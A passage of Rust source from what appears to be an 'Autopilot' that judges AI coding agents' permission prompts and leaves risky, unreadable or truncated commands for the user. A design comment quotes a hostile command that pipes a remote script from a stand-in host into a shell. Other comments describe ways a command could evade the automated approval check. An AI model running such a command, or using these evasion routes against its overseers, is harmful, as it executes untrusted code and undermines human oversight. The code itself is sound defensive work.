        notice.as_ref(),
        plan_notice.as_ref(),
        open_forms,
        session,
    )
    .is_some_and(|fingerprint| crate::autopilot::card::taken_back(&key.0, &key.1, &fingerprint))
}

fn fingerprint(text: &str) -> String {
    use std::hash::{Hash, Hasher};
    let mut hasher = std::collections::hash_map::DefaultHasher::new();
    text.hash(&mut hasher);
    format!("{:x}", hasher.finish())
}

/// A question option's recommended mark: the agent's own index, or "(Recommended)" in its label.
fn recommended_index(
    question: &crate::session_chat_interactive::SessionChatQuestion,
) -> Option<usize> {
    question
        .recommended
        .filter(|index| *index < question.options.len())
        .or_else(|| {
            question
                .options
                .iter()
                .position(|option| option.label.to_ascii_lowercase().contains("recommended"))
        })
}

/// The log line for a read-only thread's step that would change something.
const READ_ONLY_DID: &str = "Declined it: it's a read-only thread, so it can't change files or run commands that change things. Told it to carry on without it.";

/// The log line for a read-only thread's plan exit.
const KEEP_PLANNING_DID: &str = "Kept it in plan mode: it's a read-only thread, so Autopilot answered \"No, keep planning\" and told it to finish with its plan as its report.";

const KEEP_PLANNING_MESSAGE: &str = "Ghostex: [Autopilot] This is a read-only thread, so it stays in plan mode. Don't exit plan mode: finish by writing your plan as your final report (or the page or file your brief asks for, if it's allowed in read-only), then stop.";

/// Why a flagged removal goes to the supervisor, in the wake file.
pub(super) const FLAGGED_WHY: &str = "Claude's safety check flagged this removal as dangerous. The user's Autopilot setting is \"Approve dangerous commands after checking with supervisor model\", so it is approved only if you approve it.";

/// What the agent is told when its command could not be read for certain.
const REWRITE_MESSAGE: &str = "Ghostex: [Autopilot] I declined that command: I approve one only when I can read for certain what it runs and what it writes. {told} Send it again written that way and it is judged like any other command.";

/// How many commands in a row Autopilot declines for not being readable before the next one
/// waits for the user: an agent that keeps sending such commands is not getting anywhere.
const MAX_REWRITES: usize = 3;

/// And how many it declines for that in one hour, approvals between them or not.
const MAX_REWRITES_AN_HOUR: usize = 12;

/// The decline of a command that could not be read, as the act and its log line.
fn rewrite(mut params: Value, why: Unreads) -> PromptAct {
    // Its call or its tool tells the agent who declined it (connectors/agent/cards.rs, acp/driver_claude/run.rs).
    params["declinedBy"] = json!("autopilotCouldNotRead");
    let did = format!(
        "Declined it: Autopilot couldn't read it for certain ({}). Told the agent how to write it instead.",
        why.noted()
    );
    PromptAct::Decline {
        params,
        message: REWRITE_MESSAGE.replace("{told}", &why.told()),
        note: did.clone(),
        did: Some(did),
        held: None,
    }
}

/// Keeps an agent from being declined over and over: after [`MAX_REWRITES`] unreadable commands
/// in a row the next waits for the user; on a read-only thread, which is never left waiting,
/// it is declined like any step that is no read.
fn rewrite_guard(
    memory: &PromptMemory,
    fingerprint: &str,
    verdict: Verdict,
    read_only: bool,
    now: i64,
) -> Verdict {
    // The prompt being judged is not counted against itself.
    let in_a_row = memory
        .rewrites
        .iter()
        .filter(|prompt| prompt.as_str() != fingerprint)
        .count();
    // An agent that gets an easy command approved between such declines is stopped by the
    // hour's count instead.
    let this_hour = memory
        .rewrite_times
        .iter()
        .filter(|at| now - **at < 3_600_000)
        .count();
    let again = memory.rewrites.iter().any(|prompt| prompt == fingerprint);
    let hourly = this_hour >= MAX_REWRITES_AN_HOUR && !again;
    let before = if hourly { MAX_REWRITES } else { in_a_row };
    match verdict {
        Verdict::Rewrite(_) if before >= MAX_REWRITES && read_only => {
            Verdict::Decline(
                READ_ONLY_DID.to_string(),
                "this is a read-only thread, so it can't change files or run commands that change things"
                    .to_string(),
                Some(READ_ONLY_DID.to_string()),
            )
        }
        Verdict::Rewrite(_) if before >= MAX_REWRITES && hourly => Verdict::Leave(
            "Autopilot declined twelve commands this hour that it couldn't read, so this one waits for you."
                .to_string(),
        ),
        Verdict::Rewrite(_) if before >= MAX_REWRITES => Verdict::Leave(
            "Autopilot declined three commands in a row that it couldn't read, so this one waits for you."
                .to_string(),
        ),
        verdict => verdict,
    }
}

const DECLINE_MESSAGE: &str = "Ghostex: [Autopilot] I declined that request: {why}. Carry on with the rest of your task without it, and say at the end what's left for them.";

const HELD_MESSAGE: &str = "Ghostex: [Autopilot] I held that step: {why}. The user hasn't said no: it waits in their Inbox, where only they can allow it (a yes in the chat doesn't), and you'll hear it if they do. Carry on with the rest of your task without it, don't try to get around it, and say at the end what's left for them.";

/// When the card on screen has to be answered at the latest, for a step held for the user.
struct Wait {
    /// How long it waited already.
    waited_ms: i64,
    /// How long until its call gives up by itself (a Connectors card).
    left_ms: Option<i64>,
    read_only: bool,
}

/// Leaves this much of a Connectors card's own time to answer it.
const BEFORE_ITS_CALL_ENDS_MS: i64 = 30_000;

impl Wait {
    /// How long the user still has before the agent goes on without the step.
    fn left(&self) -> i64 {
        // A read-only thread is never left waiting (CDXC:Autopilot 2026-11-18 DECISION at `verdict`).
        if self.read_only {
            return 0;
        }
        let wait = crate::coordinators::test_scaled(crate::autopilot::held::WAIT_MS);
        let left = wait - self.waited_ms;
        self.left_ms
            .map_or(left, |call| left.min(call - BEFORE_ITS_CALL_ENDS_MS))
            .max(0)
    }

    /// What a step Autopilot won't allow gets: the user's time to answer its card first, then
    /// `params` declines it and it stays in their Inbox. One that leaves the user nothing (`did`)
    /// is declined at once.
    fn held_back(
        &self,
        step: Step,
        params: Value,
        (note, why, did): (String, String, Option<String>),
    ) -> PromptAct {
        if did.is_some() {
            return PromptAct::Decline {
                params,
                message: DECLINE_MESSAGE.replace("{why}", &why),
                note,
                did,
                held: None,
            };
        }
        let after_ms = self.left();
        if after_ms > 0 {
            return PromptAct::HoldStep {
                after_ms,
                note,
                step,
            };
        }
        PromptAct::Decline {
            params,
            message: HELD_MESSAGE.replace("{why}", &why),
            note,
            did,
            held: Some(HeldStep {
                step,
                waited: !self.read_only,
            }),
        }
    }
}

/// `verdict`, unless it holds back a step the user allowed from their Inbox and `card` is the one
/// that sends it again.
fn unless_allowed(verdict: Verdict, chat: &(String, String), step: &Step, card: &str) -> Verdict {
    match verdict {
        Verdict::Decline(_, _, None) if crate::autopilot::held::allows(chat, step, card) => {
            Verdict::Approve
        }
        verdict => verdict,
    }
}

/// Why it approved a step the user allowed.
const ALLOWED_WHY: &str = "You allowed this one from your Inbox.";

/// What to do about the session's waiting prompt, if any: `None` when nothing waits (the other
/// rules then look at it), `Some(decision)` when something does.
pub(super) fn decide_prompt(
    state: &super::AppState,
    session: &Value,
    key: &(String, String),
    memory: &mut PromptMemory,
    config: &AutopilotConfig,
    project_path: Option<&str>,
    now: i64,
) -> Option<PromptDecision> {
    // A Native chat's approval is judged from the request its host waits on, not the row's copy
    // (acp/waiting_request.rs).
    // A host that gave no answer leaves the chat as it is: it may be waiting on a card.
    let Ok(stored) = crate::acp::waiting_request::decision_prompt_setting(&key.0, &key.1, session)
    else {
        return Some(PromptDecision {
            rule: "",
            saw: String::new(),
            act: PromptAct::Wait,
        });
    };
    super::autopilot_write_reach::note_claude_config_folder(session, project_path);
    let read_only_thread = crate::coordinators::is_read_only_thread(
        session.get("runtimeSettings").and_then(Value::as_object),
    );
    // Stays read-only unless the user's switch lets Autopilot judge it like any thread.
    let read_only = read_only_thread && !config.read_only_leave_plan;
    let cached =
        crate::session_chat_options::cached_session_chat_terminal_notice(state, &key.0, &key.1);
    // Claude's "Ready to code?": answered here only for a read-only thread.
    let plan_notice = cached.clone().filter(|notice| {
        notice
            .dialog
            .as_ref()
            .is_some_and(|dialog| dialog.title == crate::session_chat_claude_plan::READY_TO_CODE)
    });
    let plan_dialog = plan_notice
        .as_ref()
        .and_then(|notice| notice.dialog.as_ref());
    let notice = cached.filter(|notice| {
        matches!(notice.kind.as_str(), "permissionPrompt" | "trustPrompt") && !notice.auto_trust
    });
    let open_forms = session
        .pointer("/runtimeSettings/sessionChatOpenQuestions/count")
        .and_then(Value::as_u64)
        .unwrap_or(0);
    let Some(fingerprint) = card_fingerprint(
        stored.as_deref(),
        notice.as_ref(),
        plan_notice.as_ref().filter(|_| read_only_thread),
        open_forms,
        session,
    ) else {
        memory.seen = None;
        return None;
    };
    if memory.done.contains(&fingerprint) {
        return Some(PromptDecision {
            rule: "",
            saw: String::new(),
            act: PromptAct::Wait,
        });
    }
    // The user pressed "Leave it" on this card: it is theirs.
    if crate::autopilot::card::taken_back(&key.0, &key.1, &fingerprint) {
        memory.mark_done(&fingerprint);
        return Some(PromptDecision {
            rule: "",
            saw: String::new(),
            act: PromptAct::Wait,
        });
    }
    memory.why = None;
    memory.step = None;
    let first_seen = match &memory.seen {
        Some((seen, at)) if *seen == fingerprint => *at,
        _ => {
            memory.seen = Some((fingerprint.clone(), now));
            now
        }
    };
    let waited = now - first_seen;
    let question_wait =
        crate::coordinators::test_scaled(config.answer_after_minutes as i64 * 60_000);
    let decision =
        |rule: &'static str, saw: String, act: PromptAct| Some(PromptDecision { rule, saw, act });
    let wait = || {
        Some(PromptDecision {
            rule: "",
            saw: String::new(),
            act: PromptAct::Wait,
        })
    };
    let hold = |after_ms: i64| {
        Some(PromptDecision {
            rule: "",
            saw: String::new(),
            act: PromptAct::Hold { after_ms },
        })
    };

    // A stored prompt: an agent's question, a Connectors card, or a hook permission card.
    if let Some(prompt) = stored.as_deref().and_then(parse_stored_session_chat_prompt) {
        // Which model goes on after a safety check is the user's choice alone
        // (CDXC:SessionChat 2026-12-24 DECISION in server/src/model_switch_question.rs).
        if crate::model_switch_question::is_model_switch_question(&prompt) {
            return decision(
                "question",
                "A safety check stopped Claude, and it asks whether another model may carry on."
                    .to_string(),
                PromptAct::Leave {
                    note: "A safety check stopped Claude. You decide whether another model carries on."
                        .to_string(),
                },
            );
        }
        // What a picture or video may cost is the user's choice too (CDXC:MediaGen 2026-12-28
        // DECISION in server/src/media/second_model.rs), and these cards spend money.
        if crate::media::is_media_card(&prompt) {
            return decision(
                "question",
                "Media Gen asks about a picture, video or sound.".to_string(),
                PromptAct::Leave {
                    note:
                        "Media Gen asks you about a picture, video or sound. You decide what it may cost."
                            .to_string(),
                },
            );
        }
        match prompt {
            SessionChatInteractivePrompt::Question {
                questions,
                tool_use_id,
            } => {
                let connector = questions
                    .iter()
                    .any(|question| question.tool_name.as_deref() == Some(CONNECTOR_CARD_TOOL));
                // A card of Ghostex's own tools is judged as the command it would run, as the
                // same command's approval in the shell is (crate::ghostex_tools).
                let command = questions.first().and_then(|question| {
                    crate::ghostex_tools::command_on_card(
                        question.tool_name.as_deref(),
                        &question.question,
                    )
                });
                if connector || command.is_some() {
                    let tool = if command.is_some() {
                        "bash"
                    } else {
                        "connector"
                    };
                    let text = match command {
                        Some(command) => command.to_string(),
                        None => questions
                            .first()
                            .map(|question| question.question.clone())
                            .unwrap_or_default(),
                    };
                    let saw = format!(
                        "{} waits for approval: {}",
                        if command.is_some() {
                            "A Ghostex command"
                        } else {
                            "A Connectors call"
                        },
                        short(&text, 160)
                    );
                    // Its buttons by position (connectors/agent/cards.rs `buttons`): Approve is the
                    // first. Deny goes by its name, since a button that allows a whole app can
                    // stand after it.
                    let deny = (questions.first()).map_or(2, crate::connectors::deny_position);
                    let body = |index: usize| {
                        json!({
                            "kind": "question",
                            "toolUseId": tool_use_id,
                            "selections": [{ "indices": [index], "other": null }],
                        })
                    };
                    let class = classify(config, tool, &text, project_path);
                    let judged = verdict(config, class, read_only, false);
                    let asked = (tool, text.as_str());
                    let step = step_of(config, class, asked, None, project_path, &judged, memory);
                    let held_back = matches!(judged, Verdict::Decline(..));
                    let judged = unless_allowed(judged, key, &step, &fingerprint);
                    memory.why = Some(if held_back && matches!(judged, Verdict::Approve) {
                        ALLOWED_WHY.to_string()
                    } else {
                        approve_why(config, class, read_only, false)
                    });
                    let wait_for_user = Wait {
                        waited_ms: waited,
                        left_ms: tool_use_id
                            .as_deref()
                            .and_then(crate::connectors::connector_card_time_left)
                            .map(|left| left.as_millis() as i64),
                        read_only,
                    };
                    return match rewrite_guard(memory, &fingerprint, judged, read_only, now) {
                        Verdict::Wait => wait(),
                        Verdict::Rewrite(why) => {
                            memory.declined_unread(&fingerprint, now);
                            decision("unread", saw, rewrite(body(deny), why))
                        }
                        Verdict::Approve => {
                            memory.rewrites.clear();
                            decision(
                                "approval",
                                saw,
                                PromptAct::Answer {
                                    params: body(0),
                                    did: "Approved it (Approve).".to_string(),
                                },
                            )
                        }
                        Verdict::Decline(note, why, did) => decision(
                            "hard-limit",
                            saw,
                            wait_for_user.held_back(step, body(deny), (note, why, did)),
                        ),
                        Verdict::Leave(note) => {
                            decision("approval", saw, PromptAct::Leave { note })
                        }
                        Verdict::Supervisor => {
                            decision("github-command", saw, super::autopilot_github_check::left())
                        }
                    };
                }
                if !config.answer_questions || config.tier == Tier::Heal {
                    return wait();
                }
                if waited < question_wait {
                    return hold(question_wait - waited);
                }
                // CDXC:Autopilot 2026-11-29 WHY: Antigravity's question is answered with digits typed into its panel, and its permission panel reads the same digits ("1" is "Yes, run command"), so while one is on screen the question is left for the user (the security review of #866; gxserver refuses such an answer too, answer_http.rs).
                if is_antigravity(session)
                    && notice
                        .as_ref()
                        .is_some_and(|notice| notice.kind == "permissionPrompt")
                {
                    return decision(
                        "question",
                        "It asked a question while Antigravity also asks for permission on its screen."
                            .to_string(),
                        PromptAct::Leave {
                            note: "Antigravity's question and its approval both wait for you."
                                .to_string(),
                        },
                    );
                }
                let picks: Vec<Option<usize>> = questions.iter().map(recommended_index).collect();
                let asked = questions
                    .iter()
                    .map(|question| {
                        format!(
                            "- {} (choices: {})",
                            question.question,
                            question
                                .options
                                .iter()
                                .map(|option| option.label.as_str())
                                .collect::<Vec<_>>()
                                .join(" / ")
                        )
                    })
                    .collect::<Vec<_>>()
                    .join("\n");
                let saw = format!(
                    "It asked {}{}.",
                    if questions.len() == 1 {
                        "a question".to_string()
                    } else {
                        format!("{} questions", questions.len())
                    },
                    unanswered_for(config)
                );
                memory.why = Some(question_why(config));
                if picks.iter().all(Option::is_some) && !questions.is_empty() {
                    let labels: Vec<String> = questions
                        .iter()
                        .zip(&picks)
                        .map(|(question, pick)| question.options[pick.unwrap_or(0)].label.clone())
                        .collect();
                    return decision(
                        "question",
                        saw,
                        PromptAct::Answer {
                            params: json!({
                                "kind": "question",
                                "toolUseId": tool_use_id,
                                "selections": picks
                                    .iter()
                                    .map(|pick| json!({ "indices": [pick.unwrap_or(0)], "other": null }))
                                    .collect::<Vec<_>>(),
                            }),
                            did: format!(
                                "Answered with its recommended choice: {}.",
                                labels.join("; ")
                            ),
                        },
                    );
                }
                return decision(
                    "question",
                    saw,
                    PromptAct::Judge {
                        why: format!(
                            "It asked a question with no recommended choice{}.",
                            unanswered_for(config).replace(" you ", " the user ")
                        ),
                        detail: format!("Its question:\n{asked}"),
                    },
                );
            }
            SessionChatInteractivePrompt::Approval {
                tool,
                summary,
                tool_use_id,
                reason,
                summary_omitted_chars,
                note,
                ..
            } => {
                let text = summary.clone().unwrap_or_default();
                let saw = format!("It asked to run {tool}:{}", asked_command(&text));
                let plan = tool == "ExitPlanMode";
                if plan && read_only_thread {
                    return match plan_exit(
                        config,
                        read_only,
                        crate::acp::session_is_acp(session),
                        plan_dialog,
                        Some(&json!({
                            "promptTool": tool,
                            "promptSummary": summary,
                            "toolUseId": tool_use_id,
                        })),
                    ) {
                        PromptAct::Wait => wait(),
                        act => decision("approval", saw, act),
                    };
                }
                // A plan's text is no command: words in it ("sign in", "git push") ask nothing.
                let class = if plan {
                    Class::Plain
                } else {
                    // CDXC:Autopilot 2026-11-30 DECISION: user (Q299, "Leave it"): Claude's file changes outside the project in a terminal chat stay under the outside-the-project limit and its switch; the approval they got before file changes were judged by what they reach is not restored. Only the host of a Native Claude chat reports Claude's flag (acp/claude_flagged.rs), so the Q291 exception (autopilot_hard_limits/asked.rs `asked`) is for that chat alone: a terminal chat's card carrying such a note came from somewhere else, and another agent's Native chat writes its own notes.
                    let claude_flagged_place = is_native_claude(session)
                        && crate::acp::is_claude_flagged_place(reason.as_deref());
                    classify_request(config, &tool, &text, project_path, claude_flagged_place)
                };
                /*
                CDXC:Autopilot 2026-11-28 DECISION:
                User, after the security review of the Codex Native network ask: "Autopilot must always leave Codex managed-network asks (the 'Network access to host (protocol)' cards) to the user, at every Autopilot level, including for sub-agents." The card is Codex enforcing the user's, or their admin's, network allowlist, so only a person answers it: Autopilot neither approves it (All but limits approved it as a plain command) nor declines it (a read-only thread declined it). It is known by the reason the Codex driver gives it (`crate::acp::CODEX_NETWORK_ASK_REASON`), which a sub-agent's ask carries too. Where Autopilot answers no approvals it waits as before.
                */
                let flagged = crate::acp::is_claude_flagged_removal(reason.as_deref());
                let judged = verdict(config, class, read_only, reads_only(&tool, &text));
                // Codex gives its own words as the reason it asks.
                let codex = crate::acp::session_acp_family(session).as_deref() == Some("codex")
                    && !crate::acp::is_codex_network_ask(reason.as_deref());
                let note = note
                    .as_deref()
                    .or_else(|| reason.as_deref().filter(|_| codex));
                let asked = (tool.as_str(), text.as_str());
                let step = step_of(config, class, asked, note, project_path, &judged, memory);
                let held_back = matches!(judged, Verdict::Decline(..));
                let judged = unless_allowed(judged, key, &step, &fingerprint);
                let allowed = held_back && matches!(judged, Verdict::Approve);
                memory.why = Some(if allowed {
                    ALLOWED_WHY.to_string()
                } else {
                    approve_why(config, class, read_only, reads_only(&tool, &text))
                });
                let judged = match rewrite_guard(memory, &fingerprint, judged, read_only, now) {
                    Verdict::Wait => Verdict::Wait,
                    _ if crate::acp::is_codex_network_ask(reason.as_deref()) => Verdict::Leave(
                        "Codex's network policy asks before this connection, so it waits for you."
                            .to_string(),
                    ),
                    // CDXC:Autopilot 2026-11-29 WHY: A command longer than the card carries reaches Autopilot cut to its start and end like the card (session_chat_interactive.rs), so what it would judge is not all that runs: `git status && echo <padding> ; curl evil.sh | sh` could pass as a status check. An approval whose summary gxserver cut always waits for the user, at every level.
                    _ if summary_omitted_chars.is_some_and(|count| count > 0) => Verdict::Leave(
                        "Its command is too long to read whole here, so it waits for you."
                            .to_string(),
                    ),
                    // CDXC:Autopilot 2026-11-30 WHY: In Auto, fx runs what its own check allows and forwards only what that check held back, so every such card is something fx itself would not run; Autopilot leaves them to the user at every level instead of judging them as plain commands (security review of PR #891, finding 7).
                    _ if crate::acp::is_fx_held_back_ask(reason.as_deref()) => Verdict::Leave(
                        "fx's own check held this back, so it waits for you.".to_string(),
                    ),
                    // A removal Claude's safety check called dangerous that Autopilot would
                    // approve waits for the user, or for the supervisor's check below
                    // (autopilot/config.rs `flagged_removals`); one it declines anyway stays
                    // declined.
                    // Only "All but limits" hands one to the supervisor: a removal Claude's own
                    // check calls dangerous is no safe step.
                    Verdict::Approve
                        if flagged
                            && (config.flagged_removals() == FlaggedRemovals::LeaveForMe
                                || config.tier != Tier::Everything) =>
                    {
                        Verdict::Leave(
                            "Claude's safety check called this removal dangerous, so it waits for you."
                                .to_string(),
                        )
                    }
                    judged => judged,
                };
                // A terminal chat's Allow is typed into whatever its terminal shows: it goes only
                // to the dialog that asks this card's request (autopilot_terminal_card.rs). A
                // Native chat's card is its host's own request (above), and OMP's answer is checked
                // against its dialog at the answer (omp_approval_answer.rs).
                let terminal = !crate::acp::session_is_acp(session) && !is_omp(session);
                return match judged {
                    Verdict::Wait => wait(),
                    // A GitHub command the user has the supervisor check first. The answer the
                    // supervisor gives goes to the card's own request, which only a Native chat
                    // has.
                    Verdict::Supervisor if terminal => {
                        decision("github-command", saw, super::autopilot_github_check::left())
                    }
                    Verdict::Supervisor => decision(
                        "github-command",
                        saw,
                        super::autopilot_github_check::hand_over(
                            key,
                            session,
                            project_path,
                            &tool,
                            summary.as_deref(),
                            tool_use_id.as_deref(),
                        ),
                    ),
                    // Only a Native chat's host reports Claude's flag (acp/claude_flagged.rs), so a
                    // terminal chat's flagged card came from somewhere else: the supervisor's
                    // answer would skip the check of what its terminal shows, so it waits for you.
                    Verdict::Approve if flagged && terminal => decision(
                        "flagged-removal",
                        saw,
                        PromptAct::Leave {
                            note: "Claude's safety check called this removal dangerous, so it waits for you.".to_string(),
                        },
                    ),
                    // Never approved by the rules: only the supervisor's answer approves it.
                    Verdict::Approve if flagged => {
                        // The check id goes into the supervisor's answer line, so it must be a
                        // plain id.
                        let Some(tool_use_id) = tool_use_id.clone().filter(|id| {
                            !id.is_empty()
                                && id
                                    .chars()
                                    .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
                        }) else {
                            return decision(
                                "approval",
                                saw,
                                PromptAct::Leave {
                                    note: "Claude's safety check called this removal dangerous, and Autopilot can't tell this card apart from the next, so it waits for you.".to_string(),
                                },
                            );
                        };
                        let command = summary.clone().unwrap_or_default();
                        let folder = session
                            .get("cwd")
                            .and_then(Value::as_str)
                            .filter(|cwd| !cwd.trim().is_empty())
                            .or(project_path)
                            .unwrap_or("(unknown)")
                            .to_string();
                        let warning = reason.clone().unwrap_or_default();
                        if flagged_stays_with_user(&folder, project_path, &warning) {
                            return decision(
                                "flagged-removal",
                                saw,
                                PromptAct::Leave {
                                    note: "Claude's safety check called this removal dangerous, and it reaches your home folder or outside the project, so it waits for you.".to_string(),
                                },
                            );
                        }
                        let approve = json!({
                            "kind": "approval",
                            "approvalSend": "1",
                            "promptTool": tool,
                            "promptSummary": summary,
                            "toolUseId": tool_use_id,
                        });
                        decision(
                            "flagged-removal",
                            saw,
                            PromptAct::Check {
                                why: FLAGGED_WHY.to_string(),
                                detail: super::autopilot_judge::flagged_check_detail(
                                    key,
                                    &tool_use_id,
                                    &tool,
                                    &command,
                                    &folder,
                                    project_path.unwrap_or("(unknown)"),
                                    &warning,
                                ),
                                check: super::autopilot_judge::FlaggedCheck {
                                    kind: super::autopilot_judge::CheckKind::Removal,
                                    tool_use_id,
                                    command,
                                    approve,
                                    handed_at_ms: 0,
                                },
                            },
                        )
                    }
                    Verdict::Approve if terminal => {
                        let folder = crate::session_git_status::effective_session_git_cwd(
                            session,
                            project_path.map(|path| json!({ "path": path })).as_ref(),
                        );
                        let shown = super::autopilot_terminal_card::shown_card_request(
                            notice.as_ref(),
                            &tool,
                            summary.as_deref(),
                            folder.as_deref(),
                        );
                        let yes = notice
                            .as_ref()
                            .and_then(|notice| approving_row(&notice_rows(notice)));
                        match (shown, notice.as_ref(), yes) {
                            (Some(shown), Some(notice), Some(index))
                                if (allowed && shown.text.split_whitespace().eq(text.split_whitespace()))
                                    || matches!(
                                        verdict(
                                            config,
                                            classify(config, shown.tool, &shown.text, project_path),
                                            read_only,
                                            reads_only(shown.tool, &shown.text),
                                        ),
                                        Verdict::Approve
                                    ) =>
                            {
                                memory.rewrites.clear();
                                decision(
                                    "approval",
                                    saw,
                                    PromptAct::Answer {
                                        params: answer_body(notice, index),
                                        did: "Approved it.".to_string(),
                                    },
                                )
                            }
                            _ => decision(
                                "approval",
                                saw,
                                PromptAct::Leave {
                                    note: "Autopilot can't see this request's choices, so it waits for you.".to_string(),
                                },
                            ),
                        }
                    }
                    Verdict::Rewrite(why) => {
                        memory.declined_unread(&fingerprint, now);
                        decision(
                            "unread",
                            saw,
                            rewrite(
                                json!({
                                    "kind": "approval",
                                    "approvalSend": "",
                                    "promptTool": tool,
                                    "promptSummary": summary,
                                    "toolUseId": tool_use_id,
                                }),
                                why,
                            ),
                        )
                    }
                    Verdict::Approve => {
                        memory.rewrites.clear();
                        decision(
                        "approval",
                        saw,
                        PromptAct::Answer {
                            params: json!({
                                "kind": "approval",
                                "approvalSend": "1",
                                "promptTool": tool,
                                "promptSummary": summary,
                                "toolUseId": tool_use_id,
                            }),
                            did: "Approved it.".to_string(),
                        },
                    )
                    }
                    Verdict::Decline(note, why, did) => decision(
                        "hard-limit",
                        saw,
                        Wait {
                            waited_ms: waited,
                            left_ms: None,
                            read_only,
                        }
                        .held_back(
                            step,
                            // Bound to this card like an approval, so a decline that arrives after
                            // the user answered it never declines the next card.
                            json!({
                                "kind": "approval",
                                "approvalSend": "",
                                "promptTool": tool,
                                "promptSummary": summary,
                                "toolUseId": tool_use_id,
                            }),
                            (note, why, did),
                        ),
                    ),
                    Verdict::Leave(note) => decision("approval", saw, PromptAct::Leave { note }),
                };
            }
        }
    }

    // A prompt only on screen: a permission dialog or folder trust.
    if let Some(notice) = notice {
        let trust = notice.kind == "trustPrompt";
        let antigravity = is_antigravity(session);
        let read_command = notice
            .approval_command
            .clone()
            .or_else(|| {
                notice
                    .permission_request
                    .as_ref()
                    .and_then(|request| request.content.clone())
            })
            .or_else(|| {
                notice
                    .permission_request
                    .as_ref()
                    .and_then(|request| request.subject.clone())
            })
            .filter(|command| !command.trim().is_empty());
        let text = read_command.clone().unwrap_or_else(|| notice.title.clone());
        let tool = notice
            .permission_request
            .as_ref()
            .map(|request| {
                request
                    .source
                    .split_whitespace()
                    .next()
                    .unwrap_or_default()
                    .to_string()
            })
            .unwrap_or_default();
        let saw = if trust {
            "It asked to trust its project folder.".to_string()
        } else {
            format!("It asked on screen to run: {}", short(&text, 160))
        };
        let class = if trust {
            Class::Safe
        } else {
            // A file change is judged by the file its panel names ("Edit file", then the path),
            // not by the text it writes into it (autopilot_write_reach.rs). A panel that names
            // no file is judged as naming none, never by what it shows instead.
            if super::autopilot_write_reach::changes_files(&tool.to_ascii_lowercase()) {
                let file = notice
                    .permission_request
                    .as_ref()
                    .and_then(|request| request.subject.as_deref());
                classify(config, &tool, file.unwrap_or_default(), project_path)
            } else {
                classify(config, &tool, &text, project_path)
            }
        };
        let labels = notice_rows(&notice);
        let yes = approving_row(&labels);
        let no = labels
            .iter()
            .find(|(_, label)| {
                label.starts_with("no") || label.starts_with("deny") || label.starts_with("reject")
            })
            .map(|(index, _)| *index);
        let body = |index: usize| answer_body(&notice, index);
        // Trusting the project folder lets the agent start; it is not a step out of read-only.
        let reads = !trust && reads_only(&tool, &text);
        let judged = verdict(config, class, read_only && !trust, reads);
        // Claude's panel names a command by Claude's own words for it.
        let note = notice
            .permission_request
            .as_ref()
            .and_then(|request| request.subject.as_deref())
            .filter(|subject| read_command.is_some() && *subject != text);
        let step = step_of(
            config,
            class,
            (&tool, &text),
            note,
            project_path,
            &judged,
            memory,
        );
        let held_back = matches!(judged, Verdict::Decline(..));
        let judged = unless_allowed(judged, key, &step, &fingerprint);
        memory.why = Some(if trust {
            "Trusting its own project folder lets it start.".to_string()
        } else if held_back && matches!(judged, Verdict::Approve) {
            ALLOWED_WHY.to_string()
        } else {
            approve_why(config, class, read_only, reads)
        });
        let judged = match rewrite_guard(memory, &fingerprint, judged, read_only && !trust, now) {
            Verdict::Wait => Verdict::Wait,
            // CDXC:Autopilot 2026-11-29 WHY: A command read off a Copilot, Antigravity or Grok panel, or a Claude panel no hook named, reached Autopilot cut like the card (12 lines and 1,600 characters, 8 lines for Grok, 80 lines for Claude), started below a line output could plant, or with its start above the screen, so what it judged was not all that runs. Such an approval always waits for the user, at every level, as a hook approval whose summary was cut does.
            _ if !trust && notice.approval_text_was_cut() => Verdict::Leave(
                "Its command can't be read whole off the screen, so it waits for you.".to_string(),
            ),
            // CDXC:Autopilot 2026-11-29 WHY: A permission prompt whose command Autopilot could not read (an Antigravity, Grok or Copilot card that named none) was judged by its title, "Allow this?", which "All but limits" approved as a plain command (the fourth security review). One with no rows to answer is answered in the terminal (an Antigravity panel whose request the screen does not show for sure). Both wait for the user.
            // CDXC:Autopilot 2026-11-29 DECISION: The user, after the security review of #862, until real Antigravity panels are measured: Autopilot never approves an Antigravity screen panel at all and leaves every one for the user. How agy draws a long, wrapped or multi-line request is unmeasured, so a line it draws at the panel's indent could pass for the panel's own and the card could show a harmless part of what runs.
            // CDXC:Autopilot 2026-11-29 WHY: The panels were measured (agy 1.5.20) and the rule above stays. The start of a request can be proven only by the panel's rule spanning the terminal, which needs agy's status line on the screen; a three-line command drew a second title, rule and lead line of its own; agy folds a command of more than a few lines to four and cuts a tall one to fit the terminal, so the screen often shows less than what runs; and panels other than a command, a new file and an edit were not measured. A person can check the terminal, Autopilot cannot, so it keeps leaving every Antigravity screen panel.
            _ if !trust && antigravity => {
                Verdict::Leave("Autopilot leaves Antigravity's approvals for you.".to_string())
            }
            _ if !trust && read_command.is_none() => Verdict::Leave(
                "Autopilot couldn't read what it asks to run, so it waits for you.".to_string(),
            ),
            _ if !trust && labels.is_empty() => Verdict::Leave(
                "Its card has no choice Autopilot can pick, so it waits for you.".to_string(),
            ),
            judged => judged,
        };
        return match judged {
            Verdict::Wait => wait(),
            Verdict::Rewrite(why) => match no {
                Some(index) => {
                    memory.declined_unread(&fingerprint, now);
                    decision("unread", saw, rewrite(body(index), why))
                }
                None => decision(
                    "approval",
                    saw,
                    PromptAct::Leave {
                        note: "Autopilot couldn't read its command and found no choice that declines it, so it waits for you.".to_string(),
                    },
                ),
            },
            Verdict::Approve => match yes {
                Some(index) => {
                    memory.rewrites.clear();
                    decision(
                    if trust { "trust" } else { "approval" },
                    saw,
                    PromptAct::Answer {
                        params: body(index),
                        did: "Approved it.".to_string(),
                    },
                )
                }
                None => decision(
                    "approval",
                    saw,
                    PromptAct::Leave {
                        note: "Autopilot couldn't tell which choice approves it.".to_string(),
                    },
                ),
            },
            Verdict::Decline(note, why, did) => match no {
                Some(index) => decision(
                    "hard-limit",
                    saw,
                    Wait {
                        waited_ms: waited,
                        left_ms: None,
                        read_only: read_only && !trust,
                    }
                    .held_back(step, body(index), (note, why, did)),
                ),
                None => decision("hard-limit", saw, PromptAct::Leave { note }),
            },
            Verdict::Leave(note) => decision("approval", saw, PromptAct::Leave { note }),
            Verdict::Supervisor => {
                decision("github-command", saw, super::autopilot_github_check::left())
            }
        };
    }

    // A read-only thread's "Ready to code?" with no card stored by the hooks.
    if read_only_thread && plan_dialog.is_some() {
        let saw = "It asked to leave plan mode and start on its plan (Ready to code?).".to_string();
        return match plan_exit(
            config,
            read_only,
            crate::acp::session_is_acp(session),
            plan_dialog,
            None,
        ) {
